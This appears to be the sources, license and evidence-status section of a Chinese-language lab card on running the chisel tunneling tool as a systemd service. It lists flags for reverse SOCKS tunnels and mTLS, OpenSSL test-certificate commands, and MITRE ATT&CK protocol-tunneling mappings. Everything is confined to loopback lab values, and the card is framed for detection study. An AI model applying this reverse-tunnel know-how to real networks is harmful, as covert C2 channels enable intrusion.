- 检测与主机资料：[C2流量与协议特征/检测映射.md](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[JA3与JA4指纹构造注释](../../C2流量与协议特征/拆解注释/JA3与JA4指纹构造注释.md)、[Linux systemd 诊断](../../../../Linux/操作命令卡/systemd诊断.md)、[systemd 服务执行环境原文正文](../../../../参考资料/引用原文/systemd服务执行环境/原文正文.md) 与 [systemd.exec 来源说明](<../../../../参考资料/来源说明/systemd.exec 官方执行环境手册.md>)。

### 官方文档与上游出处（取得日期 2026-12-23，本卡未重新联网抓取）

| 来源 | URL | 版本与核对内容 | 许可与适用条件 |
| --- | --- | --- | --- |
| jpillora/chisel 官方仓库 | <https://github.com/jpillora/chisel> | chisel 1.13.x：`server`/`client` 子命令与旗标 `--port`、`--reverse`、`--socks5`、`--authfile`（`pass`/`restrict` 对象写法与 `users.json`）、`--tls-cert`/`--tls-key`/`--tls-ca`（mTLS）、`--fingerprint`、`--keepalive`（默认 25s）、`AUTH` 环境变量、`R:<端口>:socks` 反向条目、TLS 上 WebSocket 升级与内层 SSH 复用。按官方仓库 README 与 1.13.x 帮助文本约定静态核对；`chisel server --help`/`client --help` 的精确旗标、`--fingerprint` 格式、默认 `--keepalive 25s` 与日志措辞需在隔离靶场复核 | MIT License；本卡未修改、未重打包、未分发 chisel 二进制与源码，仅以原版二进制为运行前提 |
| systemd.exec 手册 | <https://www.freedesktop.org/software/systemd/man/latest/systemd.exec.html> | `EnvironmentFile=`（PID 1 读取 `KEY=VALUE`）、`User=`/`Group=`、`NoNewPrivileges=`、`ProtectSystem=strict`、`ProtectHome=true`、`PrivateTmp=true`、`ProtectKernelTunables=`/`ProtectControlGroups=`/`ProtectKernelModules=`、`RestrictAddressFamilies=`、`RestrictNamespaces=`、`LockPersonality=`、`MemoryDenyWriteExecute=`、`RestrictRealtime=`、`UMask=`、`LimitNOFILE=`、`SyslogIdentifier=`；按库内 `systemd.exec` 核对记录与来源说明转引 | 手册 XML 的 SPDX 标识为 LGPL-2.1-or-later（据库内来源说明）；指令最低 systemd 版本随条目而异，本卡以 systemd 252+ 为教学基线 |
| systemd.service / systemd.unit / systemd-analyze 手册 | <https://www.freedesktop.org/software/systemd/man/latest/systemd.service.html> ；<https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html> ；<https://www.freedesktop.org/software/systemd/man/latest/systemd-analyze.html> | `Type=simple`、`ExecStart=`、`Restart=on-failure`、`RestartSec=5`、`TimeoutStopSec=`；`systemd-analyze verify` 校验单元语法、指令与可执行路径/依赖（不验证 chisel 旗标、authfile 语义、证书链或 `EnvironmentFile` 内容） | LGPL-2.1-or-later（据 systemd 手册常规许可与库内来源说明）；`verify` 输出可能因 systemd 版本不同，以本机 `systemd-analyze --version` 为准 |
| OpenSSL 3.x 官方文档 | <https://www.openssl.org/docs/> | `req -x509 -newkey rsa -noenc -addext -subj`、`x509 -req -CA -CAkey -CAcreateserial -extfile -fingerprint -sha256`、`verify -CAfile`、`pkey -pubout`：生成测试 CA 与证书、校验证书链与公钥匹配、计算叶证书 SHA-256 指纹 | OpenSSL 3.x 许可（Apache-2.0）；仅用于自建测试 CA/证书，默认以 OpenSSL 3.5 LTS 命令行接口为基线，旧版本 `-noenc` 等选项名可能不同 |
| Python 3 标准库文档 | <https://docs.python.org/3/library/json.html> ；<https://docs.python.org/3/library/http.server.html> | `json.loads` 的 `object_pairs_hook` 用于拒绝重复键、`json.dumps` 生成 JSON Lines；`python3 -m http.server --bind 127.0.0.1 --directory <dir>` 作为探针的本机回环 HTTP 目标（需 Python 3.11+） | PSF-2.0；本卡脚本仅用标准库与命令行模块 |
| curl 手册页 | <https://curl.se/docs/manpage.html> | `--socks5-hostname 127.0.0.1:<SOCKS_PORT>`（由代理侧解析目标名）、`--max-time`、`-w '%{http_code}'`、`-o`：经反向 SOCKS 访问回环 HTTP 目标并取状态码 | curl 许可（MIT-like，由发行版打包）；仅访问 `127.0.0.1:<LAB_HTTP_PORT>` |
| MITRE ATT&CK：T1572、T1573.002 | <https://attack.mitre.org/techniques/T1572/> ；<https://attack.mitre.org/techniques/T1573/002/> | Protocol Tunneling 与 Encrypted Channel: Asymmetric Cryptography 编号、名称与归属对照 | © MITRE，CC BY-SA 4.0；编号与名称仅作出处标注与事实映射 |

### 许可

本卡文字、systemd 单元与环境文件模板、`chisel-lab-setup.sh` 与 `chisel-lab-probe.sh` 辅助脚本均为项目原创补写，采用 MIT 许可，编写日期 2026-12-23。chisel 为原版二进制（jpillora，MIT License），本卡未修改内核、未重打包、未在库内分发二进制，仅以其官方旗标与配置约定为运行前提；systemd 手册机制事实按对应 LGPL-2.1-or-later 文档说明转引；OpenSSL、Python、curl 等为标准工具/运行时引用，按各自许可使用；MITRE ATT&CK 编号与名称归 The MITRE Corporation 所有并按 CC BY-SA 4.0 标注。示例中的 `127.0.0.1`、端口 `8443`/`1080`/`8080`、用户名 `chisel_lab`、测试 CA `CN=CSKF Lab Test CA`、`chisel-lab.json`、错误口令 `wrong-lab-pass-*`、`chisel_lab` 日志与示意时间戳均为隔离靶场或虚构值，不含真实域名、公网 IP、私钥、令牌或外部服务地址。适用条件：chisel 1.13.x（原版二进制）、Linux x86_64 与 systemd 252+、OpenSSL 3.5 LTS、Python 3.11+、Bash 5.x，仅在已授权隔离靶场内使用；Windows 只作文本对照，不运行 systemd 单元。

证据状态：**文档核对**（静态阅读库内规范、命令卡与公开的 chisel/systemd/OpenSSL 文档约定，未在隔离靶场安装或运行 chisel 1.13.x、未启动 systemd 单元、未实际 TLS 握手或经 SOCKS 取数、未采集 journald 与抓包；认证失败/ACL 拒绝/重复握手的日志措辞、`--fingerprint` 格式、`AUTH` 环境变量与默认 `--keepalive 25s` 的实机表现均待隔离靶场复核）。

取得日期：2026-12-23。



